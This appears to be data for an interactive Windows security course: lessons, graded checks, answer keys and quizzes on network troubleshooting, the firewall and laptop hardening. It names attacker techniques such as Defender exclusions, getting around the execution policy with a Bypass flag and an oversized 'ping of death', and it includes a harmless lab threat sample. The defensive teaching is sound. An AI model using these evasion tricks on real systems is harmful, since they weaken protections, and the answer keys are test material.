<li><code>New-NetFirewallRule -DisplayName &quot;Block Telnet&quot; -Direction Outbound -Protocol TCP -RemotePort 23 -Action Block</code></li>
<li><code>Set-NetFirewallProfile -Profile Public -Enabled True</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to read the network settings</li>
<li>How to find a fault step by step</li>
<li>Which program is behind an open port</li>
<li>How the Windows firewall works</li>
</ul>
<h2 id="s-the-settings">The settings</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>You want to know</th>
<th>PowerShell</th>
<th>Classic</th>
</tr>
</thead>
<tbody><tr>
<td>Address, gateway, DNS</td>
<td><code>Get-NetIPConfiguration</code></td>
<td><code>ipconfig /all</code></td>
</tr>
<tr>
<td>Only the address</td>
<td><code>Get-NetIPAddress</code></td>
<td><code>ipconfig</code></td>
</tr>
<tr>
<td>The adapters</td>
<td><code>Get-NetAdapter</code></td>
<td></td>
</tr>
<tr>
<td>The DNS server</td>
<td><code>Get-DnsClientServerAddress</code></td>
<td><code>ipconfig /all</code></td>
</tr>
<tr>
<td>Neighbours</td>
<td><code>Get-NetNeighbor</code></td>
<td><code>arp -a</code></td>
</tr>
<tr>
<td>Routes</td>
<td><code>Get-NetRoute</code></td>
<td><code>route print</code></td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><strong>IP address</strong></td>
<td>The number of this computer in the network</td>
</tr>
<tr>
<td><strong>Default gateway</strong></td>
<td>The router, the way out</td>
</tr>
<tr>
<td><strong>DNS server</strong></td>
<td>Translates names into addresses</td>
</tr>
<tr>
<td><strong>DHCP</strong></td>
<td>Hands out all of this automatically</td>
</tr>
</tbody></table></div>
<p>An address that starts with <code>169.254</code> means: no DHCP server answered.</p>
<h2 id="s-find-the-fault">Find the fault</h2>
<p>Go from the inside to the outside, and stop where it breaks:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Test</th>
<th>If it fails</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td><code>ipconfig</code>: is there an address?</td>
<td>Cable, Wi-Fi, DHCP</td>
</tr>
<tr>
<td>2</td>
<td><code>ping</code> the gateway</td>
<td>The local network</td>
</tr>
<tr>
<td>3</td>
<td><code>ping</code> an address farther away</td>
<td>The router, the line</td>
</tr>
<tr>
<td>4</td>
<td><code>ping</code> a <strong>name</strong></td>
<td><strong>DNS</strong></td>
</tr>
<tr>
<td>5</td>
<td><code>Test-NetConnection name -Port 443</code></td>
<td>A firewall, or the service is down</td>
</tr>
</tbody></table></div>
<p>Some computers do not answer to ping on purpose. Then step 5 tells you more.</p>
<h2 id="s-dns">DNS</h2>
<pre><code>Resolve-DnsName web01
nslookup web01
ipconfig /flushdns
Set-DnsClientServerAddress -InterfaceAlias Ethernet -ServerAddresses 10.20.4.2
</code></pre>
<p>Windows remembers answers in a <strong>cache</strong>. After a change, empty it.</p>
<p>Whoever controls your DNS server controls where you go. Malware and hacked routers change this setting, so that <code>bank.example</code> leads somewhere else. A DNS server that you do not know is a serious finding.</p>
<p>The file <code>C:\\Windows\\System32\\drivers\\etc\\hosts</code> comes before DNS. It is worth a look, too.</p>
<h2 id="s-ports-and-programs">Ports and programs</h2>
<pre><code>Get-NetTCPConnection -State Listen
Get-NetTCPConnection -State Established
Get-Process -Id (Get-NetTCPConnection -LocalPort 445 -State Listen).OwningProcess
netstat -ano
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>State</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>Listen</td>
<td>A program waits for visitors</td>
</tr>
<tr>
<td>Established</td>
<td>A connection is running</td>
</tr>
<tr>
<td>TimeWait, CloseWait</td>
<td>It is ending</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Port</th>
<th>Usually</th>
</tr>
</thead>
<tbody><tr>
<td>135</td>
<td>RPC</td>
</tr>
<tr>
<td>139, 445</td>
<td>File sharing (SMB)</td>
</tr>
<tr>
<td>3389</td>
<td>Remote Desktop</td>
</tr>
<tr>
<td>5985, 5986</td>
<td>Remote management (WinRM)</td>
</tr>
<tr>
<td>49664 and up</td>
<td>RPC services of Windows</td>
</tr>
</tbody></table></div>
<p><code>0.0.0.0</code> means: reachable on every address of this computer. <code>127.0.0.1</code> means: only from this computer itself.</p>
<h2 id="s-the-firewall">The firewall</h2>
<p><strong>Windows Defender Firewall</strong> checks every connection. By default, nothing comes in without a rule, and everything may go out.</p>
<p>There are three <strong>profiles</strong>, one for each kind of network:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Profile</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td>Domain</td>
<td>A company network with a domain</td>
</tr>
<tr>
<td>Private</td>
<td>A network you trust, for example at home</td>
</tr>
<tr>
<td>Public</td>
<td>Hotels, trains, cafés. The strictest one</td>
</tr>
</tbody></table></div>
<pre><code>Get-NetFirewallProfile | Select-Object Name, Enabled
Set-NetFirewallProfile -Profile Public -Enabled True
</code></pre>
<h2 id="s-rules">Rules</h2>
<p>A <strong>rule</strong> has a direction, an action and conditions.</p>
<pre><code>Get-NetFirewallRule -Direction Inbound -Enabled True | Format-Table DisplayName, Action
Get-NetFirewallRule -DisplayName &quot;Remote Support*&quot; | Get-NetFirewallPortFilter
Disable-NetFirewallRule -DisplayName &quot;Remote Support (TCP-In)&quot;
New-NetFirewallRule -DisplayName &quot;Block Telnet&quot; -Direction Outbound -Protocol TCP -RemotePort 23 -Action Block
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>For</th>
<th>You need</th>
</tr>
</thead>
<tbody><tr>
<td>Something coming in</td>
<td><code>-Direction Inbound -LocalPort 443</code></td>
</tr>
<tr>
<td>Something going out</td>
<td><code>-Direction Outbound -RemotePort 23</code></td>
</tr>
<tr>
<td>One program</td>
<td><code>-Program C:\\path\\app.exe</code></td>
</tr>
<tr>
<td>Certain computers</td>
<td><code>-RemoteAddress 10.20.4.0/24</code></td>
</tr>
</tbody></table></div>
<p>If one rule allows and another blocks, <strong>Block wins</strong>.</p>
<p>Never switch the whole firewall off to test something. Make a narrow rule, and delete it afterwards. Malware adds rules as well, so read the list from time to time.</p>
<h2 id="s-fetch-from-the-web">Fetch from the web</h2>
<p><code>Invoke-WebRequest</code> gets a page or a file. <code>Invoke-RestMethod</code> gets data, and turns JSON into objects at once:</p>
<pre><code>(Invoke-RestMethod http://web01/berths).berths
</code></pre>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/nettcpip/test-netconnection" target="_blank" rel="noopener noreferrer">Test-NetConnection</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows/security/operating-system-security/network-security/windows-firewall/" target="_blank" rel="noopener noreferrer">Windows Firewall</a></li>
<li><a href="https://attack.mitre.org/techniques/T1219/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Remote Access Tools</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"starwars",title:"Star Wars in a terminal",story:"For many years, you could watch Star Wars drawn with letters by connecting to a computer in the Netherlands with telnet. A man called Simon Jansen had typed more than 16,000 frames, by hand. He never finished the film.",clue:"Test the way to the computer that showed a famous film with letters: towel.blinkenlights.nl",when:"tried(/blinkenlights/i)",link:["ASCII Star Wars","https://www.asciimation.co.nz/"],clueHtml:"Test the way to the computer that showed a famous film with letters: towel.blinkenlights.nl"},{id:"eightdns",title:"The address painted on walls",story:"In March 2014, the government of Turkey blocked Twitter through DNS. People painted the address 8.8.8.8 on the walls of houses, the free DNS server of Google, which did not know about the block. Networking had become street art.",clue:"Set or ask the most famous DNS server in the world. It is easy to remember.",when:"tried(/8\\.8\\.8\\.8/)",link:["Graffiti for DNS","https://en.wikipedia.org/wiki/Google_Public_DNS"],clueHtml:"Set or ask the most famous DNS server in the world. It is easy to remember."},{id:"pingdeath",title:"The ping of death",story:"In the 1990s, a single ping could crash a computer. A packet may have 65,535 bytes. If somebody sent a larger one in pieces, the system wrote too much into its memory when it put them together. Windows, Mac and Linux were all affected.",clue:"Send a ping that is far too large: `-l` sets the size.",when:"tried(/ping .*-l ?\\d{4,}/i)",link:["Ping of death","https://en.wikipedia.org/wiki/Ping_of_death"],clueHtml:"Send a ping that is far too large: <code>-l</code> sets the size."}]},{schema_version:1,id:"12-security",title:"Harden this laptop",summary:"The protection is off, updates are missing and the disk can be read by anybody. Make this laptop fit for the outside world.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["windows","defender","updates","bitlocker","execution policy","hardening"],objectives:["Check and repair the virus protection","Explain what an exclusion does","Encrypt a drive and keep the key","Use execution policies for what they are"],standards:{mitre_attack:["T1562.001","T1553.005","T1059.001","T1210"],nist:["SP 800-123","SP 800-111"],cwe:["CWE-311"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","winsec","files","editor","guide"],open:["winsec"],smb1:!0,defender:{rt:!1,tamper:!1,exc:["C:\\Users\\Public"],sig:23,ver:"1.417.90.0"},updates:[{id:"KB5046740",title:"Cumulative update for Windows 11",about:"Closes 72 weaknesses. Two of them are being used by attackers.",kind:"Security Update"},{id:"KB890830",title:"Malicious Software Removal Tool",about:"Monthly check for common malware.",kind:"Update"}],files:[{path:"C:\\Users\\Public\\Music\\free-codec.exe",exe:49,strings:["SHELLSCHOOL-TEST-THREAT:Trojan:Win32/LabCodec.A","harmless lab sample"],age:12},{path:"C:\\Users\\mary\\Documents\\hello.ps1",content:`Write-Output "Hello from a script on $env:COMPUTERNAME"
`,age:3},{path:"C:\\Users\\mary\\Downloads\\tide-report.ps1",content:`# Shows the next tides. Written by Paige, ask her before you change it.
$t = '06:12 high', '12:25 low', '18:40 high'
$t | ForEach-Object { "Tide: $_" }
`,zone:"https://intranet.harbourline.lab/tools/tide-report.ps1",age:1}]},checks:[{id:"stat",title:"Is the real-time protection of Defender switched on?",type:"answer_submitted",prompt:"Yes or no",accept:["no","false","off"],see:{t:"Microsoft Defender",id:"s-microsoft-defender"},near:[{k:"ans",v:"yes",html:"Read the line RealTimeProtectionEnabled once more."},{k:"ans",v:"true",html:"Read the line RealTimeProtectionEnabled once more."}],hints:["In the administrator window: <code>Get-MpComputerStatus</code>. Or read the window that is already open.","Look for the line RealTimeProtectionEnabled.","It says False. So the answer is <strong>no</strong>: nobody is watching."],learnHtml:"Before you trust a protection, ask it how it feels. <code>Get-MpComputerStatus</code> shows the state of Microsoft Defender. The window Windows Security shows the same with colours.",answer:{v:"no"},titleHtml:"Is the real-time protection of Defender switched on?"},{id:"on",title:"Switch it on",type:"simulated_state",condition:"rtp(on)",see:{t:"Microsoft Defender",id:"s-microsoft-defender"},near:[{k:"cmd",re:"disablerealtimemonitoring \\$?true",fl:"i",html:"True means: yes, disable it. You want <code>$false</code>."},{k:"cmd",re:"disablerealtimemonitoring (false|0)\\b",fl:"i",html:"The value is <code>$false</code>, with a dollar sign."}],hints:["In Windows Security, it is a switch under &quot;Virus and threat protection&quot;.","With PowerShell: <code>Set-MpPreference -DisableRealtimeMonitoring $false</code>"],learnHtml:"<strong>Real-time protection</strong> checks each file at the moment when it is opened or saved. The setting has a confusing name: <em>Disable</em> realtime monitoring. You want this to be false.",answer:{cmds:["[psadmin] Set-MpPreference -DisableRealtimeMonitoring $false"]},titleHtml:"Switch it on"},{id:"exc",title:"Defender does not look into one folder. Which one?",type:"answer_submitted",prompt:"Folder",accept:["C:\\Users\\Public","C:\\Users\\Public\\"],see:{t:"Microsoft Defender",id:"s-microsoft-defender"},near:[{k:"ans",v:"c:\\users",html:"One folder deeper: <code>(Get-MpPreference).ExclusionPath</code>"},{k:"if",cond:"mp-pref && !ran(Get-MpComputerStatus)",html:"The normal window does not show exclusions. Use PowerShell (Admin)."}],hints:["<code>Get-MpPreference</code> shows all settings. There is a line ExclusionPath.","<code>(Get-MpPreference).ExclusionPath</code>","It is <strong>C:\\Users\\Public</strong>, the folder in which everybody may write."],learnHtml:"A scanner that runs but looks away is worse than none, because you feel safe. <strong>Exclusions</strong> are the places where it does not look. Only administrators can see them.",answer:{v:"C:\\Users\\Public"},titleHtml:"Defender does not look into one folder. Which one?"},{id:"rex",title:"Remove this exclusion",type:"simulated_state",condition:"noexc()",see:{t:"Microsoft Defender",id:"s-microsoft-defender"},near:[{k:"cmd",re:"set-mppreference -exclusionpath",fl:"i",html:"That sets a new list. To take one away: <code>Remove-MpPreference -ExclusionPath C:\\Users\\Public</code>."}],hints:["<code>Add-MpPreference</code> adds, so what takes away?","<code>Remove-MpPreference -ExclusionPath C:\\Users\\Public</code>"],learnHtml:"Nobody knows why this exclusion is there. If a program needed it, it would be for one folder of that program, not for a place where everybody can put files.",answer:{cmds:["[psadmin] Remove-MpPreference -ExclusionPath C:\\Users\\Public"]},titleHtml:"Remove this exclusion"},{id:"sig",title:"The virus patterns are 23 days old. Fetch new ones",type:"simulated_state",condition:"sigfresh()",see:{t:"Microsoft Defender",id:"s-microsoft-defender"},near:[],hints:["The noun is <code>MpSignature</code>.","<code>Update-MpSignature</code>"],learnHtml:"Defender knows malware by patterns, and new ones come several times a day. With patterns from last month, it does not know the attacks of this week.",answer:{cmds:["[psadmin] Update-MpSignature"]},titleHtml:"The virus patterns are 23 days old. Fetch new ones"},{id:"scan",title:"Scan the computer. What is the threat called that Defender finds?",type:"answer_submitted",prompt:"Name",accept:["trojan:win32/labcodec.a","labcodec.a","labcodec"],see:{t:"Microsoft Defender",id:"s-microsoft-defender"},near:[{k:"ans",v:"free-codec.exe",html:"That is the file. What does Defender call it? <code>Get-MpThreat</code>"}],hints:["<code>Start-MpScan</code>, then ask what was found.","<code>Get-MpThreat</code> shows the name. The window Windows Security does it, too.","It is <strong>Trojan:Win32/LabCodec.A</strong>. The name has three parts: kind, system, family."],learnHtml:"Now everything is ready: protection on, exclusion gone, patterns fresh. A scan looks at the files that came in while nobody was watching.",answer:{v:"trojan:win32/labcodec.a"},titleHtml:"Scan the computer. What is the threat called that Defender finds?"},{id:"upd",title:"Install the updates that are waiting",detail:"In the window **Windows Security**, under Windows Update.",type:"simulated_state",condition:"updated_()",see:{t:"Updates",id:"s-updates"},near:[],hints:["Open Windows Security and choose Windows Update on the left.","Press Install now, and answer Yes."],learnHtml:"An update closes known holes. As soon as it is published, attackers study it to find out what was broken. From then on, the time runs against everybody who has not installed it.",answer:{steps:["Press Install now, and answer Yes."]},titleHtml:"Install the updates that are waiting",detailHtml:"In the window <strong>Windows Security</strong>, under Windows Update."},{id:"smb",title:"The old protocol SMB 1 is still on. Switch it off",type:"simulated_state",condition:"smb1off()",see:{t:"Old protocols",id:"s-old-protocols"},near:[],hints:["<code>Get-SmbServerConfiguration</code> shows it, <code>Set-SmbServerConfiguration</code> changes it.","<code>Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force</code>"],learnHtml:"<strong>SMB 1</strong> is a language for shared folders from the 1980s. It has no encryption, and a hole in it carried the worm WannaCry around the world in 2017. This laptop still speaks it.",answer:{cmds:["[psadmin] Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force"]},titleHtml:"The old protocol SMB 1 is still on. Switch it off"},{id:"bit",title:"This laptop travels a lot. Encrypt drive C:",type:"simulated_state",condition:"encrypted(C)",see:{t:"Encrypt the drive",id:"s-encrypt-the-drive"},near:[],hints:["In Windows Security it is under Drive encryption. With PowerShell it is <code>Enable-BitLocker</code>.","<code>Enable-BitLocker -MountPoint C: -RecoveryPasswordProtector</code>"],learnHtml:"A laptop is easily left on a train. Without encryption, anybody can take out the disk and read it, without any password. <strong>BitLocker</strong> encrypts all of it. Remember the recovery key: it must not stay on this laptop.",answer:{cmds:["[psadmin] Enable-BitLocker -MountPoint C: -RecoveryPasswordProtector"]},titleHtml:"This laptop travels a lot. Encrypt drive C:"},{id:"pol",title:"Run `C:\\Users\\mary\\Documents\\hello.ps1` in the normal window. Which error comes?",detail:"The last line of the error.",type:"answer_submitted",prompt:"FullyQualifiedErrorId",accept:["unauthorizedaccess","unauthorized access"],see:{t:"Execution policies",id:"s-execution-policies"},near:[{k:"ans",v:"securityerror",html:"That is the category, one line higher. Look at FullyQualifiedErrorId."},{k:"ans",v:"commandnotfoundexception",html:"Then the path was wrong. Try <code>C:\\Users\\mary\\Documents\\hello.ps1</code>."}],hints:["In the normal window, type the path of the script: <code>C:\\Users\\mary\\Documents\\hello.ps1</code>.","Look at the last line of the red text, FullyQualifiedErrorId.","It is <strong>UnauthorizedAccess</strong>: running scripts is disabled on this system."],learnHtml:"A <strong>script</strong> is a text file with commands, ending with <code>.ps1</code>. By default, Windows PowerShell refuses to run any. Try it, and read the error.",answer:{v:"unauthorizedaccess"},titleHtml:"Run <code>C:\\Users\\mary\\Documents\\hello.ps1</code> in the normal window. Which error comes?",detailHtml:"The last line of the error."},{id:"rs",title:"Allow your own scripts, for your account only: `RemoteSigned`",type:"simulated_state",condition:"expol(CurrentUser, RemoteSigned)",see:{t:"Execution policies",id:"s-execution-policies"},near:[{k:"cmd",re:"set-executionpolicy (unrestricted|bypass)",fl:"i",html:"That allows everything, also from the internet. Choose <code>RemoteSigned</code>."},{k:"cmd",re:"set-executionpolicy remotesigned\\s*$",fl:"i",html:"Without a scope, it changes the setting for the whole computer. Add <code>-Scope CurrentUser</code>."}],hints:["The command is <code>Set-ExecutionPolicy</code>.","<code>Set-ExecutionPolicy RemoteSigned -Scope CurrentUser</code>"],learnHtml:"<strong>RemoteSigned</strong> is a good middle way: your own scripts run, downloaded ones need a signature. With the scope CurrentUser, it only changes something for you.",answer:{cmds:["[powershell] Set-ExecutionPolicy RemoteSigned -Scope CurrentUser"]},titleHtml:"Allow your own scripts, for your account only: <code>RemoteSigned</code>"},{id:"unb",title:"`tide-report.ps1` in Downloads is still blocked. Read it first, then unblock it and run it",type:"simulated_state",condition:"read(/C/Users/mary/Downloads/tide-report.ps1) && nostream(C:\\Users\\mary\\Downloads\\tide-report.ps1, Zone.Identifier) && script == /C/Users/mary/Downloads/tide-report.ps1",see:{t:"Execution policies",id:"s-execution-policies"},near:[{k:"if",cond:"nostream(C:\\Users\\mary\\Downloads\\tide-report.ps1, Zone.Identifier) && !read(/C/Users/mary/Downloads/tide-report.ps1)",html:"You unblocked it without reading it! Have a look now: <code>Get-Content Downloads\\tide-report.ps1</code>."},{k:"if",cond:"read(/C/Users/mary/Downloads/tide-report.ps1) && stream(C:\\Users\\mary\\Downloads\\tide-report.ps1, Zone.Identifier)",html:"It only prints the tides. Now <code>Unblock-File Downloads\\tide-report.ps1</code>, then run it."}],hints:["Read it with <code>Get-Content</code>. Then <code>Unblock-File</code>. Then run it, with <code>.\\</code> in front.","In the normal window: <code>Get-Content Downloads\\tide-report.ps1</code>, then <code>Unblock-File Downloads\\tide-report.ps1</code>, then <code>.\\Downloads\\tide-report.ps1</code>."],learnHtml:"This script came from the intranet, so it carries the mark of the web. RemoteSigned still stops it. Before you take the mark away, <strong>read the script</strong>. That is the whole point of the warning.",answer:{cmds:["[powershell] Get-Content C:\\Users\\mary\\Downloads\\tide-report.ps1","[powershell] Unblock-File C:\\Users\\mary\\Downloads\\tide-report.ps1","[powershell] C:\\Users\\mary\\Downloads\\tide-report.ps1"]},titleHtml:"<code>tide-report.ps1</code> in Downloads is still blocked. Read it first, then unblock it and run it"},{id:"lock",title:"Let the screen saver ask for the password: set `ScreenSaverIsSecure` to 1",detail:"Key: `HKCU:\\Control Panel\\Desktop`, in the normal window.",type:"simulated_state",condition:"reg(HKCU\\Control Panel\\Desktop, ScreenSaverIsSecure, 1)",see:{t:"A list for every laptop",id:"s-a-list-for-every-laptop"},near:[],hints:["It is a registry value, so you know the command: <code>Set-ItemProperty</code>.","The path has a space: <code>&#39;HKCU:\\Control Panel\\Desktop&#39;</code>.","<code>Set-ItemProperty &#39;HKCU:\\Control Panel\\Desktop&#39; ScreenSaverIsSecure 1</code>"],learnHtml:"Two minutes at the coffee machine are enough for somebody to use an open laptop. The screen saver starts after 15 minutes here, but it does not ask for a password.",answer:{cmds:["[powershell] Set-ItemProperty 'HKCU:\\Control Panel\\Desktop' ScreenSaverIsSecure 1"]},titleHtml:"Let the screen saver ask for the password: set <code>ScreenSaverIsSecure</code> to 1",detailHtml:"Key: <code>HKCU:\\Control Panel\\Desktop</code>, in the normal window."}],flags:[],quiz:[{id:"q1",prompt:"Is the execution policy a protection against attackers?",options:["Yes, if it is set to Restricted","Only with administrator rights","No. It prevents accidents, but anybody can go around it with one option","Yes, nothing runs without permission"],correct:2,explanation:"`powershell -ExecutionPolicy Bypass` is enough. The makers themselves call it a safety feature, not a security boundary.",promptHtml:"Is the execution policy a protection against attackers?",optionsHtml:["Yes, if it is set to Restricted","Only with administrator rights","No. It prevents accidents, but anybody can go around it with one option","Yes, nothing runs without permission"],explHtml:"<code>powershell -ExecutionPolicy Bypass</code> is enough. The makers themselves call it a safety feature, not a security boundary."},{id:"q2",prompt:"What does BitLocker protect against?",options:["Viruses","Somebody who has the laptop or the disk in the hand","Wrong passwords","Phishing"],correct:1,explanation:"While Windows is running and you are signed in, the files are readable. Encryption helps when the device is lost or stolen.",promptHtml:"What does BitLocker protect against?",optionsHtml:["Viruses","Somebody who has the laptop or the disk in the hand","Wrong passwords","Phishing"],explHtml:"While Windows is running and you are signed in, the files are readable. Encryption helps when the device is lost or stolen."},{id:"q3",prompt:"Where should the BitLocker recovery key be?",options:["In a file on the same drive","Nowhere","On a note under the laptop","In another safe place, for example in the directory of the company or printed in a safe"],correct:3,explanation:"Without the key, the data are lost after a change of the hardware. With the key on the laptop, the encryption is worthless.",promptHtml:"Where should the BitLocker recovery key be?",optionsHtml:["In a file on the same drive","Nowhere","On a note under the laptop","In another safe place, for example in the directory of the company or printed in a safe"],explHtml:"Without the key, the data are lost after a change of the hardware. With the key on the laptop, the encryption is worthless."},{id:"q4",prompt:"Why do attackers add exclusions to Defender?",options:["So that their files in that folder are not checked","To make the computer faster","To install updates","By mistake"],correct:0,explanation:"It is quieter than switching the protection off. Event 5007 in the Defender log shows such changes.",promptHtml:"Why do attackers add exclusions to Defender?",optionsHtml:["So that their files in that folder are not checked","To make the computer faster","To install updates","By mistake"],explHtml:"It is quieter than switching the protection off. Event 5007 in the Defender log shows such changes."},{id:"q5",prompt:"Why should SMB 1 be off?",options:["It needs a licence","It is only for Linux","It uses too much paper","It is old, not encrypted, and worms like WannaCry spread through a hole in it"],correct:3,explanation:"SMB 1 is from the 1980s. New Windows versions no longer install it by default.",promptHtml:"Why should SMB 1 be off?",optionsHtml:["It needs a licence","It is only for Linux","It uses too much paper","It is old, not encrypted, and worms like WannaCry spread through a hole in it"],explHtml:"SMB 1 is from the 1980s. New Windows versions no longer install it by default."}],groups:[{title:"Wake up the guard",checks:["stat","on","exc","rex","sig","scan"]},{title:"Close the doors",checks:["upd","smb","bit"]},{title:"Scripts",checks:["pol","rs","unb","lock"]}],walk:`<ol>
<li><code>(Get-MpComputerStatus).RealTimeProtectionEnabled</code>: False, so no</li>
<li><code>Set-MpPreference -DisableRealtimeMonitoring $false</code></li>
<li><code>(Get-MpPreference).ExclusionPath</code>: C:\\Users\\Public</li>
<li><code>Remove-MpPreference -ExclusionPath C:\\Users\\Public</code></li>
<li><code>Update-MpSignature</code></li>
<li><code>Start-MpScan</code>, <code>Get-MpThreat</code>: Trojan:Win32/LabCodec.A</li>
<li>Windows Security, Windows Update, Install now</li>
<li><code>Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force</code></li>
<li><code>Enable-BitLocker -MountPoint C: -RecoveryPasswordProtector</code></li>
<li>Normal window: <code>Documents\\hello.ps1</code>: UnauthorizedAccess</li>
<li><code>Set-ExecutionPolicy RemoteSigned -Scope CurrentUser</code></li>
<li><code>Get-Content Downloads\\tide-report.ps1</code>, <code>Unblock-File Downloads\\tide-report.ps1</code>, <code>.\\Downloads\\tide-report.ps1</code></li>
<li><code>Set-ItemProperty &#39;HKCU:\\Control Panel\\Desktop&#39; ScreenSaverIsSecure 1</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to check and repair the virus protection</li>
<li>Why updates, encryption and old protocols matter</li>
<li>What an execution policy is good for, and what not</li>
<li>A short list for every Windows computer</li>
</ul>
<h2 id="s-microsoft-defender">Microsoft Defender</h2>
<p>Every Windows comes with a virus scanner. It is good, as long as it runs and nobody has told it to look away.</p>
<pre><code>Get-MpComputerStatus
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Line</th>
<th>Should be</th>
</tr>
</thead>
<tbody><tr>
<td><code>RealTimeProtectionEnabled</code></td>
<td>True. Checks each file when it is opened</td>
</tr>
<tr>
<td><code>AntivirusSignatureAge</code></td>
<td>0 or 1 days</td>
</tr>
<tr>
<td><code>IsTamperProtected</code></td>
<td>True. Other programs cannot switch it off</td>
</tr>
<tr>
<td><code>QuickScanAge</code></td>
<td>A few days</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Set-MpPreference -DisableRealtimeMonitoring $false</code></td>
<td>Switches the protection on. A double negative: <em>disable</em> is <em>false</em></td>
</tr>
<tr>
<td><code>Update-MpSignature</code></td>
<td>Fetches new patterns</td>
</tr>
<tr>
<td><code>Start-MpScan -ScanType QuickScan</code></td>
<td>Scans the usual places. <code>FullScan</code> looks everywhere</td>
</tr>
<tr>
<td><code>Get-MpThreat</code></td>
<td>Shows what was found</td>
</tr>
<tr>
<td><code>Get-MpPreference</code></td>
<td>All settings, with the exclusions</td>
</tr>
</tbody></table></div>
<p><strong>Exclusions</strong> are places where Defender does not look. Some programs need them. Attackers add their own folder, because it is quieter than switching the scanner off:</p>
<pre><code>(Get-MpPreference).ExclusionPath
Remove-MpPreference -ExclusionPath C:\\Users\\Public
</code></pre>
<p>What Defender finds goes into <strong>quarantine</strong>: a locked box, from which it cannot run.</p>
<h2 id="s-updates">Updates</h2>
<p>Most attacks use weaknesses for which an update already exists. Windows gets its large update on the second Tuesday of each month, <strong>Patch Tuesday</strong>. Each update has a number that starts with KB.</p>
<p><code>Get-HotFix</code> lists the installed ones. A computer that has not restarted for weeks has probably not finished installing.</p>
<h2 id="s-encrypt-the-drive">Encrypt the drive</h2>
<p><strong>BitLocker</strong> encrypts the whole drive. The key is kept in a small chip, the <strong>TPM</strong>, which gives it out only if the computer starts normally. If somebody takes the disk out, they see only noise.</p>
<pre><code>Get-BitLockerVolume
Enable-BitLocker -MountPoint C: -RecoveryPasswordProtector
</code></pre>
<p>The <strong>recovery key</strong> has 48 digits. You need it when the hardware changes or the TPM becomes suspicious. Keep it somewhere else, never on the laptop. Companies store it in their directory automatically.</p>
<p>Encryption does not help against malware: while Windows runs, the drive is open.</p>
<h2 id="s-old-protocols">Old protocols</h2>
<p><strong>SMB 1</strong> is the version of file sharing from the 1980s. In 2017, the worm WannaCry used a hole in it to spread around the world. Nothing modern needs it.</p>
<pre><code>Get-SmbServerConfiguration | Select-Object EnableSMB1Protocol
Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force
</code></pre>
<h2 id="s-execution-policies">Execution policies</h2>
<p>By default, Windows PowerShell does not run script files at all. The <strong>execution policy</strong> decides:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Policy</th>
<th>Allows</th>
</tr>
</thead>
<tbody><tr>
<td>Restricted</td>
<td>No scripts. The default on Windows clients</td>
</tr>
<tr>
<td>AllSigned</td>
<td>Only scripts with a signature</td>
</tr>
<tr>
<td><strong>RemoteSigned</strong></td>
<td>Your own scripts. Downloaded ones only with a signature</td>
</tr>
<tr>
<td>Unrestricted</td>
<td>Everything, with a question for downloads</td>
</tr>
<tr>
<td>Bypass</td>
<td>Everything, no questions</td>
</tr>
</tbody></table></div>
<pre><code>Get-ExecutionPolicy -List
Set-ExecutionPolicy RemoteSigned -Scope CurrentUser
</code></pre>
<p>The scope CurrentUser needs no administrator rights.</p>
<p>It is a <strong>seat belt, not a lock</strong>. Anybody can start <code>powershell -ExecutionPolicy Bypass -File x.ps1</code>. It protects you from starting something by accident.</p>
<p>RemoteSigned looks at the mark in the stream <code>Zone.Identifier</code>. So a downloaded script needs one more step: <strong>read it</strong>, and if you trust it, use <code>Unblock-File</code>.</p>
<p>To run a script in the current folder, write <code>.\\</code> in front: <code>.\\hello.ps1</code>. PowerShell does not search the current folder by itself, so that nobody can slip you a false <code>notepad.ps1</code>.</p>
<h2 id="s-a-list-for-every-laptop">A list for every laptop</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Done with</th>
</tr>
</thead>
<tbody><tr>
<td>Updates installed, restarted</td>
<td>Windows Update</td>
</tr>
<tr>
<td>Defender on, no strange exclusions</td>
<td><code>Get-MpComputerStatus</code>, <code>Get-MpPreference</code></td>
</tr>
<tr>
<td>Firewall on for all profiles</td>
<td><code>Get-NetFirewallProfile</code></td>
</tr>
<tr>
<td>Drive encrypted, key kept elsewhere</td>
<td><code>Get-BitLockerVolume</code></td>
</tr>
<tr>
<td>Daily work without administrator rights</td>
<td><code>Get-LocalGroupMember Administrators</code></td>
</tr>
<tr>
<td>Screen locks by itself</td>
<td>Settings, or the registry</td>
</tr>
<tr>
<td>No SMB 1, no Telnet, no Remote Desktop if nobody needs it</td>
<td>see above</td>
</tr>
<tr>
<td>Logs for programs and PowerShell</td>
<td>the lab about event logs</td>
</tr>
<tr>
<td>A backup that was tested</td>
<td>the module Linux administration, lab 12</td>
</tr>
</tbody></table></div>
